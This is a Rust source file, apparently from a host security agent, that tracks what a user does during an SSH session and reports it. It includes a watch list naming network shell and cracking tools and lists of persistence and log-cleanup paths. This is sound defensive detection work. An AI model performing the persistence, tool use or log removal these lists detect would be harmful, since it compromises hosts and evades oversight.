//! 0.9.21 (A5): the SSH session model - what a logged-in user did, from the login to the end of the session.
//!
//! Off unless the central server releases it (`policy.session` = `notable` | `full`) AND the local key allows it (`session` in agent.toml,
//! default true; environment `TYROSD_SESSION=0` always switches it off). While it is off nothing here costs anything: the process table
//! does not read the audit ids, no hook does more than one atomic load.
//!
//! What is tracked: a successful SSH login (`LoginEvent` with `session_pid` = the sshd monitor process) opens a session. Its members are
//! found by the kernel audit session id (`/proc/<pid>/sessionid` + `loginuid`, set by `pam_loginuid` and inherited by every descendant,
//! also daemonised, `setsid` and `sudo`/`su` children) - match `audit_id`, confidence 95. Without it (sshd without PAM, minimal systems,
//! containers) the parent chain from the sshd session process decides - match `ppid`, confidence 70, orphans (parent = 1) are missed.
//! Only sessions whose sshd leader the agent saw are tracked: a process cannot be put into a session by a name or a user alone.
//!
//! Actions (never keystrokes, never file contents, shell builtins only through their effect): `exec` (program start), `sudo`/`su`
//! (with the target user), `persist` (authorized_keys, cron, systemd, rc.local, shell rc, other), `file` (change of a watched file, also
//! `cleanup` = history/log removed), `net` (connection of a session process, only where a sensor reports it). The command line goes through
//! the same scrubber as the attack chains (`chainwire::scrub`: passwords, tokens, keys masked).
//!
//! Brakes: at most 32 open sessions, 1000 actions per session and 8000 in all (the rest is counted in `dropped`, which is a LOWER BOUND: a start the agent never saw is not counted; `actions_complete` is false then where the loss is known), 32 KB per report,
//! 60 reports per hour and host (the final report of a session may exceed it by 20). `notable` sends only sessions with `sudo`/`su`,
//! `persist`, `cleanup`, a root login or a program of the watch list (downloaders, network tools, account tools ...); `full` sends all.

use std::collections::VecDeque;
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicU8, Ordering};
use std::sync::Mutex;
use std::time::{Duration, Instant};

use tyrosd_proto::{LoginEvent, SessionAction, SessionReport};

use crate::proctable::Entry;

pub const MAX_SESSIONS: usize = 32;
pub const MAX_ACTIONS: usize = 1000;
pub const MAX_ACTIONS_TOTAL: usize = 8000;
pub const MAX_REPORT_BYTES: usize = 32 * 1024;
pub const MAX_REPORTS_PER_HOUR: usize = 60;
/// the final report of a session may exceed the hourly limit by this many
const FINAL_EXTRA: usize = 20;
/// look for the sshd session process of a login for this long
const RESOLVE_FOR: Duration = Duration::from_secs(15);
/// unfinished sessions are reported at most this often
const REPORT_EVERY: Duration = Duration::from_secs(30);
/// a closed session stays in memory this long (so that late events of its last seconds still count)
const KEEP_CLOSED: Duration = Duration::from_secs(5);
const UNSET: u32 = u32::MAX;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Mode {
    Off,
    Notable,
    Full,
}

static CENTRAL: AtomicU8 = AtomicU8::new(0);
static LOCAL_OFF: AtomicBool = AtomicBool::new(false);

fn mode_of(s: &str) -> Mode {
    match s {
        "notable" => Mode::Notable,
        "full" => Mode::Full,
        _ => Mode::Off,
    }
}

/// Central policy value (`{"session":"off|notable|full"}` in the heartbeat answer); anything else = off
pub fn set_central(v: &str) {
    CENTRAL.store(mode_of(v) as u8, Ordering::Relaxed);
}

/// Local key `session` in agent.toml (false = never)
pub fn set_local(allowed: bool) {
    LOCAL_OFF.store(!allowed, Ordering::Relaxed);
}

fn env_off() -> bool {
    static ENV: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *ENV.get_or_init(|| std::env::var("TYROSD_SESSION").map(|v| v.trim() == "0").unwrap_or(false))
}

pub fn mode() -> Mode {
    if env_off() || LOCAL_OFF.load(Ordering::Relaxed) {
        return Mode::Off;
    }
    match CENTRAL.load(Ordering::Relaxed) {
        1 => Mode::Notable,
        2 => Mode::Full,
        _ => Mode::Off,
    }
}

/// Name of a mode (`off` | `notable` | `full`)
pub fn mode_name(m: Mode) -> &'static str {
    match m {
        Mode::Off => "off",
        Mode::Notable => "notable",
        Mode::Full => "full",
    }
}

/// Local view for `tyrosecd status` and the inventory (`agent.session_state`): the effective mode, what the central policy says, whether the
/// local key or the environment forbids it, and the counters. No names, no commands.
pub fn state_json() -> serde_json::Value {
    let central = match CENTRAL.load(Ordering::Relaxed) {
        1 => "notable",
        2 => "full",
        _ => "off",
    };
    serde_json::json!({
        "mode": mode_name(mode()),
        "central": central,
        "local_allowed": !LOCAL_OFF.load(Ordering::Relaxed),
        "env_off": env_off(),
        "open": OPEN.load(Ordering::Relaxed),
        "tracked": TRACKED.load(Ordering::Relaxed),
        "reports_sent": REPORTS_SENT.load(Ordering::Relaxed),
        "reports_held": REPORTS_HELD.load(Ordering::Relaxed),
        "actions_dropped": ACTIONS_DROPPED.load(Ordering::Relaxed),
    })
}

/// Is the session model on? (one atomic load; the hooks check it first)
pub fn active() -> bool {
    mode() != Mode::Off
}

/// Open sessions (a hook returns at once while it is 0)
static OPEN: AtomicU64 = AtomicU64::new(0);
pub static TRACKED: AtomicU64 = AtomicU64::new(0);
pub static REPORTS_SENT: AtomicU64 = AtomicU64::new(0);
pub static REPORTS_HELD: AtomicU64 = AtomicU64::new(0);
pub static ACTIONS_DROPPED: AtomicU64 = AtomicU64::new(0);

/// what the process table may read for an exec (the audit ids cost two small file reads)
pub fn audit_ids(pid: i32) -> (u32, u32) {
    let rd = |f: &str| std::fs::read_to_string(format!("/proc/{pid}/{f}")).ok().and_then(|s| s.trim().parse::<u32>().ok()).unwrap_or(UNSET);
    let ses = rd("sessionid");
    let auid = rd("loginuid");
    // session 0 and the "unset" value mean: no audit session
    if ses == UNSET || ses == 0 || auid == UNSET {
        (0, UNSET)
    } else {
        (ses, auid)
    }
}

fn boot_id() -> String {
    static B: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    B.get_or_init(|| std::fs::read_to_string("/proc/sys/kernel/random/boot_id").map(|s| s.trim().replace('-', "")).unwrap_or_default()).clone()
}

fn now_ns() -> i64 {
    crate::now_ns()
}

// ---------------------------------------------------------------------------------------------------------------------------------
// actions

fn base(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// programs that make a session "notable" (downloaders, network and account tools, anti-forensics)
const WATCH: &[&str] = &[
    "wget", "curl", "nc", "ncat", "netcat", "socat", "nmap", "masscan", "hydra", "john", "hashcat", "chattr", "setfacl", "useradd", "usermod", "adduser", "passwd",
    "crontab", "insmod", "modprobe", "iptables", "nft", "ufw", "shred", "base64", "openssl", "gcc", "tcpdump", "strace", "gdb", "ssh-keygen", "scp", "sftp", "rsync",
    "docker", "kubectl", "history",
];

/// a user name as the system allows it (`[a-z_][a-z0-9_-]{0,31}`) or a numeric `#uid`; anything else is no user name
/// (the field is free text of the attacker and must never carry a stray argument such as `admin:secret` into the report)
fn valid_user(u: &str) -> bool {
    if let Some(n) = u.strip_prefix('#') {
        return !n.is_empty() && n.len() <= 10 && n.bytes().all(|c| c.is_ascii_digit());
    }
    let b = u.as_bytes();
    !b.is_empty() && b.len() <= 32 && (b[0].is_ascii_lowercase() || b[0] == b'_') && b.iter().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == b'_' || *c == b'-')
}

/// the checked target user, or an empty string
fn clean_user(u: &str) -> String {
    if valid_user(u) {
        crate::chainwire::scrub(u, 32)
    } else {
        String::new()
    }
}

/// `sudo`/`su` family: (kind, target user). The options of `sudo` are read only up to the first word that is not an option (that is the
/// command: a later `-u` belongs to the command, e.g. `sudo curl -u admin:secret`); `su` up to the first user word
fn priv_kind(prog: &str, cmd: &str) -> Option<(&'static str, String)> {
    let b = base(prog);
    let args: Vec<&str> = cmd.split_whitespace().skip(1).collect();
    match b {
        "sudo" | "doas" | "pkexec" | "sudoedit" => {
            let mut user = "root".to_string();
            let mut it = args.iter();
            while let Some(a) = it.next() {
                let a = *a;
                if a == "--" {
                    break;
                }
                if let Some(l) = a.strip_prefix("--") {
                    // long options: with `=value` or with the value as the next word
                    match l.split_once('=') {
                        Some(("user", v)) => user = v.to_string(),
                        Some(_) => {}
                        None => {
                            if l == "user" {
                                user = it.next().map(|v| (*v).to_string()).unwrap_or_default();
                            } else if matches!(l, "group" | "host" | "prompt" | "close-from" | "role" | "type" | "other-user" | "chdir" | "chroot" | "command-timeout") {
                                it.next();
                            }
                        }
                    }
                } else if let Some(sh) = a.strip_prefix('-') {
                    if sh.is_empty() {
                        break;
                    }
                    // short options may be bundled (`-Eu bob`, `-ubob`); the first one with a value takes the rest or the next word
                    for (i, c) in sh.char_indices() {
                        if matches!(c, 'u' | 'g' | 'h' | 'p' | 'C' | 'r' | 't' | 'T' | 'U' | 'D' | 'R') {
                            let rest = &sh[i + c.len_utf8()..];
                            let val = if rest.is_empty() { it.next().map(|v| (*v).to_string()).unwrap_or_default() } else { rest.to_string() };
                            if c == 'u' {
                                user = val;
                            }
                            break;
                        }
                    }
                } else if a.contains('=') {
                    // VAR=value for the command's environment
                } else {
                    break; // the command
                }
            }
            Some(("sudo", clean_user(&user)))
        }
        "su" => {
            // options with a value (`-s /bin/sh`, `-c cmd`, `-g grp`) are skipped together with it; the first plain word is the user
            let mut it = args.iter();
            let mut user = "root".to_string();
            while let Some(a) = it.next() {
                if matches!(*a, "-s" | "--shell" | "-c" | "--command" | "-g" | "--group" | "-G" | "--supp-group" | "-w" | "-W") {
                    it.next();
                } else if *a == "--" {
                    if let Some(u) = it.next() {
                        user = (*u).to_string();
                    }
                    break;
                } else if !a.starts_with('-') {
                    user = a.to_string();
                    break;
                }
            }
            Some(("su", clean_user(&user)))
        }
        _ => None,
    }
}

/// persistence place of a path: authorized_keys | cron | systemd | rc_local | shell_rc | other (None = no persistence place)
pub fn persist_kind(path: &str) -> Option<&'static str> {
    let l = path.to_ascii_lowercase();
    let b = base(&l);
    if b == "authorized_keys" || b == "authorized_keys2" {
        Some("authorized_keys")
    } else if l.starts_with("/etc/cron") || l.starts_with("/var/spool/cron") || l == "/etc/crontab" || l.starts_with("/etc/anacron") || l.starts_with("/var/spool/anacron") {
        Some("cron")
    } else if l.starts_with("/etc/systemd/") || l.starts_with("/lib/systemd/system") || l.starts_with("/usr/lib/systemd/system") || l.contains("/.config/systemd/user/") {
        Some("systemd")
    } else if l == "/etc/rc.local" || l.starts_with("/etc/init.d/") || l.starts_with("/etc/rc.d/") {
        Some("rc_local")
    } else if matches!(b, ".bashrc" | ".bash_profile" | ".profile" | ".zshrc" | ".bash_login" | ".zprofile") || l.starts_with("/etc/profile") || l == "/etc/bash.bashrc" || l == "/etc/environment" {
        Some("shell_rc")
    } else if l == "/etc/ld.so.preload" || l == "/etc/passwd" || l == "/etc/shadow" || l.starts_with("/etc/sudoers") || l == "/etc/ssh/sshd_config" || l.starts_with("/etc/pam.d/") {
        Some("other")
    } else {
        None
    }
}

fn cleanup_path(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    base(&l).ends_with("_history") || l.starts_with("/var/log/") || base(&l) == ".lesshst" || base(&l) == ".viminfo"
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct Action {
    pub ts_ns: i64,
    pub kind: &'static str,
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub prog: String,
    pub cmd: String,
    pub target: String,
    pub sub: String,
    pub flags: u32,
}

impl Action {
    fn wire(&self) -> SessionAction {
        SessionAction {
            ts_ns: self.ts_ns,
            kind: self.kind.into(),
            pid: self.pid,
            ppid: self.ppid,
            uid: self.uid,
            prog: self.prog.clone(),
            cmd: self.cmd.clone(),
            target: self.target.clone(),
            sub: self.sub.clone(),
            flags: self.flags,
        }
    }
}

fn exec_action(e: &Entry, inferred: bool) -> Action {
    let prog_raw = if e.exe.is_empty() { e.comm.clone() } else { e.exe.clone() };
    let prog = crate::chainwire::scrub_file(&prog_raw, 128);
    let cmd = crate::chainwire::scrub(&e.cmdline, 512);
    let mut flags = 0;
    if e.cmdline.chars().count() > 512 {
        flags |= 1;
    }
    if cmd != e.cmdline.chars().take(512).collect::<String>() {
        flags |= 2;
    }
    if inferred {
        flags |= 8;
    }
    let (kind, sub) = match priv_kind(&prog_raw, &e.cmdline) {
        Some((k, u)) => (k, u),
        None => ("exec", String::new()),
    };
    Action { ts_ns: now_ns(), kind, pid: e.pid.max(0) as u32, ppid: e.ppid.max(0) as u32, uid: e.uid.unwrap_or(0), prog, cmd, target: String::new(), sub, flags }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// tracker

/// What the search for the session process of a login found
#[derive(Clone, Debug, PartialEq)]
pub struct Resolved {
    /// the `sshd: user@pts/0` process
    pub leader: i32,
    /// the user named in its title (must be the user of the login: a forged log line cannot adopt a stranger's session)
    pub user: String,
    pub ses: u32,
    pub auid: u32,
    pub tty: String,
}

struct Pending {
    pid: i32,
    since: Instant,
    user: String,
    ip: String,
    method: String,
    port: u32,
    at_ns: i64,
    /// next search of /proc (backoff 0.25 s, 0.5 s, 1 s, 2 s: a login whose process is never found must not cost 60 full scans)
    next_scan: Instant,
    tries: u32,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum State {
    Open,
    Closed,
}

struct Sess {
    ses: u32,
    auid: u32,
    tty: String,
    login_pid: i32,
    leader: i32,
    start_ns: i64,
    end_ns: i64,
    end_reason: &'static str,
    user: String,
    ip: String,
    method: String,
    port: u32,
    audit: bool,
    state: State,
    closed_at: Option<Instant>,
    actions: Vec<Action>,
    dropped: u32,
    notable: bool,
    sent_n: usize,
    last_report: Option<Instant>,
    final_sent: bool,
    file_actions: u32,
    /// program starts of the first seconds may have been lost (the early memory overflowed before the session was found): the list is a lower bound
    lossy: bool,
}

/// Output of `tick`
pub enum Out {
    Report(SessionReport),
    Login(LoginEvent),
}

#[derive(Default)]
pub struct Tracker {
    sessions: Vec<Sess>,
    pending: Vec<Pending>,
    reports: VecDeque<Instant>,
    total_actions: usize,
    /// open update of a login that was resolved (LoginEvent with the audit data) waits for `tick`
    outq: Vec<LoginEvent>,
    /// program starts with an audit session id that belonged to no tracked session YET (a login waits for its sshd session process): kept
    /// for a few seconds and added to the session when it is found (the first commands of a script come before the sshd process is found)
    early: VecDeque<(i64, Entry)>,
    /// when the early memory last had to drop a start because it was full (0.9.21, B2: then a session found right after is marked incomplete)
    early_overflow: Option<Instant>,
    /// logins taken up in the last two minutes (the journal may deliver the same login line twice; a closed session must not be opened again)
    recent: VecDeque<(i32, Instant)>,
}

/// at most this many early program starts are kept, each at most this long
const EARLY_MAX: usize = 512;
/// 0.9.21 (B2): the journal can deliver the login line many seconds after the first commands of a fast script
const EARLY_NS: i64 = 30_000_000_000;
const RECENT_FOR: Duration = Duration::from_secs(120);

impl Tracker {
    /// A successful SSH login whose sshd monitor process is `pid`
    pub fn login(&mut self, now_ns: i64, pid: i32, user: &str, ip: &str, method: &str, port: u32) {
        if pid <= 1 || self.pending.len() >= 16 || self.sessions.iter().any(|s| s.login_pid == pid && s.state == State::Open) || self.pending.iter().any(|p| p.pid == pid) {
            return;
        }
        // the same login line twice (journal batching, a reconnect of the follower): once per login process
        while self.recent.front().is_some_and(|(_, t)| t.elapsed() >= RECENT_FOR) {
            self.recent.pop_front();
        }
        if self.recent.iter().any(|(p, _)| *p == pid) {
            return;
        }
        if self.recent.len() >= 256 {
            self.recent.pop_front();
        }
        self.recent.push_back((pid, Instant::now()));
        self.pending.push(Pending { pid, since: Instant::now(), user: user.chars().take(64).collect(), ip: ip.chars().take(64).collect(), method: method.chars().take(48).collect(), port, at_ns: now_ns, next_scan: Instant::now(), tries: 0 });
    }

    /// Logins still waiting for their sshd session process
    pub fn pending_pids(&self) -> Vec<i32> {
        self.pending.iter().map(|p| p.pid).collect()
    }

    /// The waiting logins whose search is due (backoff per login), at most `max` per step; marks them as searched
    pub fn due_pids(&mut self, max: usize) -> Vec<i32> {
        let now = Instant::now();
        let mut v = Vec::new();
        for p in self.pending.iter_mut().filter(|p| now >= p.next_scan) {
            if v.len() >= max {
                break;
            }
            p.tries += 1;
            p.next_scan = now + Duration::from_millis(match p.tries {
                1 => 250,
                2 => 500,
                3 => 1000,
                _ => 2000,
            });
            v.push(p.pid);
        }
        v
    }

    /// The search found the session process (or, after the waiting time, nothing: the monitor is then the leader, match `ppid`)
    pub fn resolved(&mut self, pid: i32, r: Option<Resolved>) {
        let Some(i) = self.pending.iter().position(|p| p.pid == pid) else { return };
        let late = self.pending[i].since.elapsed() >= RESOLVE_FOR;
        if r.is_none() && !late {
            return;
        }
        let p = self.pending.remove(i);
        // the session process names its user: another user means this log line does not belong to that process
        let r = r.filter(|r| r.user == p.user);
        if self.sessions.iter().filter(|s| s.state == State::Open).count() >= MAX_SESSIONS {
            return;
        }
        let (leader, ses, auid, tty, audit) = match r {
            Some(r) if r.ses != 0 && r.auid != UNSET => (r.leader, r.ses, r.auid, r.tty, true),
            Some(r) => (r.leader, 0, UNSET, r.tty, false),
            None => (p.pid, 0, UNSET, String::new(), false),
        };
        // the same audit session twice (a second login event of the same session): keep the first
        if audit && self.sessions.iter().any(|s| s.audit && s.ses == ses && s.state == State::Open) {
            return;
        }
        let root_login = p.user == "root" || auid == 0;
        let s = Sess {
            ses,
            auid,
            tty: tty.chars().take(16).collect(),
            login_pid: p.pid,
            leader,
            start_ns: p.at_ns,
            end_ns: 0,
            end_reason: "",
            user: p.user.clone(),
            ip: p.ip.clone(),
            method: p.method.clone(),
            port: p.port,
            audit,
            state: State::Open,
            closed_at: None,
            actions: Vec::new(),
            dropped: 0,
            notable: root_login,
            sent_n: 0,
            last_report: None,
            final_sent: false,
            file_actions: 0,
            lossy: self.early_overflow.is_some_and(|t| t.elapsed() < Duration::from_secs(40)),
        };
        // the update of the login: the same event again with the audit data (count 0: not a new login)
        self.outq.push(login_event(&s, 0));
        let (audit_ses, leader_pid, login_pid) = (s.ses, s.leader, s.login_pid);
        self.sessions.push(s);
        // program starts of this audit session that came before the session process was found
        if audit {
            let i = self.sessions.len() - 1;
            let early: Vec<(i64, Entry)> = self.early.iter().filter(|(_, e)| e.ses == audit_ses).cloned().collect();
            self.early.retain(|(_, e)| e.ses != audit_ses);
            for (ts, e) in early {
                if Self::is_sshd(&e, leader_pid, login_pid) {
                    continue;
                }
                let mut a = exec_action(&e, false);
                a.ts_ns = ts;
                if self.priv_twin(i, &a) {
                    continue;
                }
                self.push(i, a);
            }
        }
        OPEN.store(self.sessions.iter().filter(|s| s.state == State::Open).count() as u64, Ordering::Relaxed);
        TRACKED.fetch_add(1, Ordering::Relaxed);
    }

    fn is_sshd(e: &Entry, leader: i32, login_pid: i32) -> bool {
        let b = base(&e.exe);
        e.pid == leader || e.pid == login_pid || b == "sshd" || b == "sshd-session"
    }

    fn find(&self, ses: u32, pid: i32, parent: &dyn Fn(i32) -> Option<i32>) -> Option<(usize, bool)> {
        if ses != 0 {
            if let Some(i) = self.sessions.iter().position(|s| s.audit && s.ses == ses && s.state == State::Open) {
                return Some((i, false));
            }
        }
        // parent chain to the leader of a session without audit id
        if self.sessions.iter().any(|s| !s.audit && s.state == State::Open) {
            let mut cur = pid;
            for _ in 0..24 {
                if let Some(i) = self.sessions.iter().position(|s| !s.audit && s.state == State::Open && (s.leader == cur || s.login_pid == cur) && cur != pid) {
                    return Some((i, true));
                }
                match parent(cur) {
                    Some(pp) if pp > 1 && pp != cur => cur = pp,
                    _ => break,
                }
            }
        }
        None
    }

    /// `sudo` and `su` start a second process of themselves (monitor/child): the same program right below its own start is one action
    fn priv_twin(&self, i: usize, a: &Action) -> bool {
        matches!(a.kind, "sudo" | "su") && self.sessions[i].actions.iter().rev().take(8).any(|x| x.pid == a.ppid && x.prog == a.prog && x.kind == a.kind)
    }

    fn push(&mut self, i: usize, a: Action) {
        let total = self.total_actions;
        let s = &mut self.sessions[i];
        if s.actions.len() >= MAX_ACTIONS || total >= MAX_ACTIONS_TOTAL {
            s.dropped += 1;
            ACTIONS_DROPPED.fetch_add(1, Ordering::Relaxed);
            return;
        }
        if matches!(a.kind, "sudo" | "su" | "persist") || (a.kind == "file" && a.sub == "cleanup") || (a.kind == "exec" && WATCH.contains(&base(&a.prog))) {
            s.notable = true;
        }
        s.actions.push(a);
        self.total_actions += 1;
    }

    /// A program start. `parent`: parent of a PID from the process table (for sessions without an audit id)
    pub fn exec(&mut self, e: &Entry, parent: &dyn Fn(i32) -> Option<i32>) {
        if let Some((i, inferred)) = self.find(e.ses, e.pid, parent) {
            // the session process itself and the sshd processes are no actions of the user
            if Self::is_sshd(e, self.sessions[i].leader, self.sessions[i].login_pid) {
                return;
            }
            let a = exec_action(e, inferred);
            // `sudo` and `su` start a second process of themselves (monitor/child): the same program right below its own start is one action
            if self.priv_twin(i, &a) {
                return;
            }
            self.push(i, a);
        } else if e.ses != 0 {
            // 0.9.21 (B2): no session yet - the login line may still be on its way (journal delay: a fast script has finished before the
            // line arrives) or the session process is not found yet: keep the start, it may belong to that session
            let now = now_ns();
            while self.early.front().is_some_and(|(t, _)| now - *t > EARLY_NS) {
                self.early.pop_front();
            }
            if self.early.len() >= EARLY_MAX {
                self.early.pop_front();
                self.early_overflow = Some(Instant::now());
            }
            self.early.push_back((now, e.clone()));
        }
    }

    /// A change of a watched file by process `pid` (audit id `ses` of the writer from the process table)
    pub fn file(&mut self, ts_ns: i64, pid: i32, ses: u32, path: &str, op: &str, parent: &dyn Fn(i32) -> Option<i32>) {
        let Some((i, inferred)) = self.find(ses, pid, parent) else { return };
        let target = crate::chainwire::scrub_path(path).chars().take(256).collect::<String>();
        let mut a = Action { ts_ns, kind: "file", pid: pid.max(0) as u32, target, sub: op.chars().take(16).collect(), flags: if inferred { 8 } else { 0 }, ..Default::default() };
        if let Some(k) = persist_kind(path) {
            a.kind = "persist";
            a.sub = k.into();
        } else if cleanup_path(path) && matches!(op, "delete" | "truncate" | "rename" | "modify") {
            // history and logs: only the removal/truncation counts as cleanup, a normal append is a plain file action
            if matches!(op, "delete" | "truncate") {
                a.sub = "cleanup".into();
            }
        }
        if a.kind == "file" && a.sub != "cleanup" {
            // watched files that are not persistence places: bounded per session
            let s = &mut self.sessions[i];
            if s.file_actions >= 100 {
                s.dropped += 1;
                return;
            }
            s.file_actions += 1;
        }
        self.push(i, a);
    }

    /// A connection of a session process (only where a sensor reports it)
    pub fn net(&mut self, ts_ns: i64, pid: i32, ses: u32, ip: &str, port: u16, parent: &dyn Fn(i32) -> Option<i32>) {
        let Some((i, inferred)) = self.find(ses, pid, parent) else { return };
        let a = Action { ts_ns, kind: "net", pid: pid.max(0) as u32, target: format!("{ip}:{port}").chars().take(256).collect(), flags: if inferred { 8 } else { 0 }, ..Default::default() };
        self.push(i, a);
    }

    /// A process of this PID ended
    pub fn exited(&mut self, pid: i32, now_ns: i64) {
        for s in self.sessions.iter_mut().filter(|s| s.state == State::Open) {
            if s.leader == pid || s.login_pid == pid {
                // the sshd monitor ends with the connection; the leader (per-session sshd) ends first on a normal exit
                if s.login_pid == pid || s.leader == s.login_pid {
                    s.state = State::Closed;
                    s.end_ns = now_ns;
                    s.closed_at = Some(Instant::now());
                    s.end_reason = "exit";
                }
            }
        }
        OPEN.store(self.sessions.iter().filter(|s| s.state == State::Open).count() as u64, Ordering::Relaxed);
    }

    /// Sessions whose monitor process disappeared without an exit message (agent restart, PID namespace): end them as `unknown`
    pub fn sweep(&mut self, alive: &dyn Fn(i32) -> bool, now_ns: i64) {
        for s in self.sessions.iter_mut().filter(|s| s.state == State::Open) {
            if !alive(s.login_pid) {
                s.state = State::Closed;
                s.end_ns = now_ns;
                s.closed_at = Some(Instant::now());
                s.end_reason = "unknown";
            }
        }
        OPEN.store(self.sessions.iter().filter(|s| s.state == State::Open).count() as u64, Ordering::Relaxed);
    }

    fn brake(&mut self, final_msg: bool) -> bool {
        let now = Instant::now();
        while self.reports.front().is_some_and(|t| now.duration_since(*t) >= Duration::from_secs(3600)) {
            self.reports.pop_front();
        }
        let limit = MAX_REPORTS_PER_HOUR + if final_msg { FINAL_EXTRA } else { 0 };
        if self.reports.len() >= limit {
            REPORTS_HELD.fetch_add(1, Ordering::Relaxed);
            return false;
        }
        self.reports.push_back(now);
        true
    }

    /// Login updates, reports and ends due now
    pub fn tick(&mut self, mode: Mode) -> Vec<Out> {
        let mut out: Vec<Out> = self.outq.drain(..).map(Out::Login).collect();
        let mut done = Vec::new();
        for i in 0..self.sessions.len() {
            let (closed, notable) = (self.sessions[i].state == State::Closed, self.sessions[i].notable);
            let send = mode == Mode::Full || notable;
            let s = &self.sessions[i];
            let due = if closed { !s.final_sent } else { send && s.actions.len() > s.sent_n && s.last_report.is_none_or(|t| t.elapsed() >= REPORT_EVERY) };
            if closed && s.closed_at.is_some_and(|t| t.elapsed() < Duration::from_secs(1)) {
                continue;
            }
            if due {
                if closed {
                    // the end of the session is always told (LoginEvent); the report only when it is to be sent
                    let ev = login_event(&self.sessions[i], 1);
                    out.push(Out::Login(ev));
                    if send && (!self.sessions[i].actions.is_empty() || mode == Mode::Full) && self.brake(true) {
                        let r = report(&self.sessions[i], true);
                        REPORTS_SENT.fetch_add(1, Ordering::Relaxed);
                        out.push(Out::Report(r));
                    }
                    self.sessions[i].final_sent = true;
                } else if self.brake(false) {
                    let r = report(&self.sessions[i], false);
                    REPORTS_SENT.fetch_add(1, Ordering::Relaxed);
                    out.push(Out::Report(r));
                    let s = &mut self.sessions[i];
                    s.sent_n = s.actions.len();
                    s.last_report = Some(Instant::now());
                }
            }
            let s = &self.sessions[i];
            if s.final_sent && s.closed_at.is_some_and(|t| t.elapsed() >= KEEP_CLOSED) {
                done.push(i);
            }
        }
        for i in done.into_iter().rev() {
            let s = self.sessions.remove(i);
            self.total_actions = self.total_actions.saturating_sub(s.actions.len());
        }
        OPEN.store(self.sessions.iter().filter(|s| s.state == State::Open).count() as u64, Ordering::Relaxed);
        // logins that never found their process: give up after the waiting time (the monitor becomes the leader, match `ppid`)
        let stale: Vec<i32> = self.pending.iter().filter(|p| p.since.elapsed() >= RESOLVE_FOR).map(|p| p.pid).collect();
        for pid in stale {
            self.resolved(pid, None);
        }
        out
    }

    #[doc(hidden)]
    pub fn open_count(&self) -> usize {
        self.sessions.iter().filter(|s| s.state == State::Open).count()
    }
    #[doc(hidden)]
    pub fn actions_of(&self, ses: u32) -> Vec<Action> {
        self.sessions.iter().find(|s| s.ses == ses).map(|s| s.actions.clone()).unwrap_or_default()
    }
    #[doc(hidden)]
    pub fn age_pending(&mut self, secs: u64) {
        for p in self.pending.iter_mut() {
            p.since = Instant::now() - Duration::from_secs(secs);
        }
    }
    #[doc(hidden)]
    pub fn age_closed(&mut self, secs: u64) {
        for s in self.sessions.iter_mut() {
            if let Some(t) = s.closed_at {
                s.closed_at = Some(t - Duration::from_secs(secs));
            }
        }
    }
}

/// `kind` 0 = open update (audit data of the login), 1 = end
fn login_event(s: &Sess, kind: u8) -> LoginEvent {
    LoginEvent {
        service: "ssh".into(),
        success: true,
        user: s.user.clone(),
        ip: s.ip.clone(),
        port: s.port,
        method: s.method.clone(),
        count: 0,
        first_ts_ns: s.start_ns,
        session_pid: s.login_pid.max(0) as u32,
        ses: s.ses as u64,
        auid: if s.audit { s.auid as i64 } else { 0 },
        tty: s.tty.clone(),
        close_ts_ns: if kind == 1 { s.end_ns.max(1) } else { 0 },
        end_reason: if kind == 1 { s.end_reason.to_string() } else { String::new() },
        boot_id: boot_id(),
        ..Default::default()
    }
}

fn report(s: &Sess, last: bool) -> SessionReport {
    let mut r = SessionReport {
        boot_id: boot_id(),
        ses: s.ses as u64,
        auid: if s.audit { s.auid as i64 } else { 0 },
        tty: s.tty.clone(),
        login_pid: s.login_pid.max(0) as u32,
        start_ts_ns: s.start_ns,
        end_ts_ns: if last { s.end_ns } else { 0 },
        end_reason: if last { s.end_reason.to_string() } else { String::new() },
        actions: s.actions.iter().map(|a| a.wire()).collect(),
        dropped: s.dropped,
        actions_complete: s.dropped == 0 && s.audit && !s.lossy,
        r#match: if s.audit { "audit_id".into() } else { "ppid".into() },
        conf: if s.audit { 95 } else { 70 },
        r#final: last,
        src_user: s.user.clone(),
    };
    // 32 KB: cut the actions at the end until the report fits (the rest counts as dropped)
    use prost::Message;
    while r.encoded_len() > MAX_REPORT_BYTES && !r.actions.is_empty() {
        let cut = (r.actions.len() / 10).max(1);
        let keep = r.actions.len() - cut;
        r.actions.truncate(keep);
        r.dropped += cut as u32;
        r.actions_complete = false;
    }
    r
}

// ---------------------------------------------------------------------------------------------------------------------------------
// the process-wide tracker and the hooks

static TRACKER: Mutex<Option<Tracker>> = Mutex::new(None);

fn with<R>(f: impl FnOnce(&mut Tracker) -> R) -> R {
    let mut g = TRACKER.lock().unwrap_or_else(|e| e.into_inner());
    f(g.get_or_insert_with(Tracker::default))
}

fn parent_of(pid: i32) -> Option<i32> {
    crate::proctable::get(pid, None).or_else(|| crate::proctable::recall(pid)).map(|e| e.ppid)
}

/// A successful SSH login (hook of the auth thread)
pub fn note_login(pid: i32, user: &str, ip: &str, method: &str, port: u32) {
    if !active() {
        return;
    }
    with(|t| t.login(now_ns(), pid, user, ip, method, port));
}

/// A program start (hook of the process table, after the entry is stored)
pub fn on_exec(e: &Entry) {
    // 0.9.21 (B2): also without an open session: starts of a login session that the log has not reported yet are kept for a few seconds
    // (`Tracker::exec`, bounded); programs without an audit session id cost nothing here
    if (OPEN.load(Ordering::Relaxed) == 0 && e.ses == 0) || !active() {
        return;
    }
    with(|t| t.exec(e, &parent_of));
}

pub fn on_exit(pid: i32) {
    if OPEN.load(Ordering::Relaxed) == 0 {
        return;
    }
    with(|t| t.exited(pid, now_ns()));
}

/// A change of a watched file by the process `pid` (hook of the file sink); `op` = create | modify | delete | rename | truncate
pub fn on_file(ts_ns: i64, pid: i32, path: &str, op: &str) {
    if OPEN.load(Ordering::Relaxed) == 0 || !active() || pid <= 0 {
        return;
    }
    let ses = crate::proctable::get(pid, None).or_else(|| crate::proctable::recall(pid)).map(|e| e.ses).unwrap_or(0);
    with(|t| t.file(ts_ns, pid, ses, path, op, &parent_of));
